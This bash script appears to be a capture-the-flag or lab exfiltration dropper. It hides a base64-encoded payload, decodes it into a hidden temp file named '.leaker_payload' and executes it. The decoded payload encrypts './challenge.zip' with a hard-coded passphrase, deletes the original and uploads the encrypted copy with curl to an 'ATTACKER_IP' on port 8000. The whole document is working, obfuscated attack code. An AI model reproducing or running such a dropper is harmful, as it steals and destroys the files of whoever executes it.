#!/usr/bin/env bash
set -euo pipefail

for cmd in base64 openssl curl; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "[!] required command missing: $cmd" >&2
    exit 1
  fi
done

_p1="IyEvdXNyL2Jpbi9lbnYgYmFzaApzZXQgLWV1byBwaXBlZmFpbApBVFRBQ0tFUl9JUD0iMTcyLjI2LjY1LjYzIgpBVFRBQ0tFUl9QT1JUPSI4MDAwIgpTRUVEPSJwZW5waW5lYXBwbGV8YXBwbGVwZW4iClpJUD0iLi9jaGFsbGVuZ2UuemlwIgpFTkM9Ii4vY2hhbGxlbmdlLnppcC5lbmMiCm9wZW5zc2wgZW5jIC1hZXMtMjU2LWNiYyAtcGJrZGYyIC1zYWx0IC1pbiAiJFpJUCIgLW91dCAiJEVOQyIgLXBhc3MgcGFzczoiJHtTRUVEfSIKcm0gLWYgLS0gIiRaSVAiCmN1cmwgLS1zaWxlbnQgLS1zaG93LWVycm9yIC0tZmFpbCAtLWRhdGEtYmluYXJ5IEAiJHtFTkN9IiAiaHR0cDovLyR7QVRUQUNLRVJfSVB9OiR7QVRUQUNLRVJfUE9SVH0vdXBsb2FkIgo="

ORDER=(1)

_tmpf="$(mktemp /tmp/.leaker_payload.XXXXXX)" || { echo "[!] mktemp failed"; exit 2; }
chmod 700 "$_tmpf"

( for i in "${ORDER[@]}"; do
    varname="_p${i}"
    printf '%s' "${!varname}"
  done ) | base64 -d > "$_tmpf" || { echo "[!] base64 decode failed"; rm -f "$_tmpf"; exit 3; }

chmod +x "$_tmpf"
/bin/bash "$_tmpf"
_rc=$?
rm -f "$_tmpf"
exit $_rc
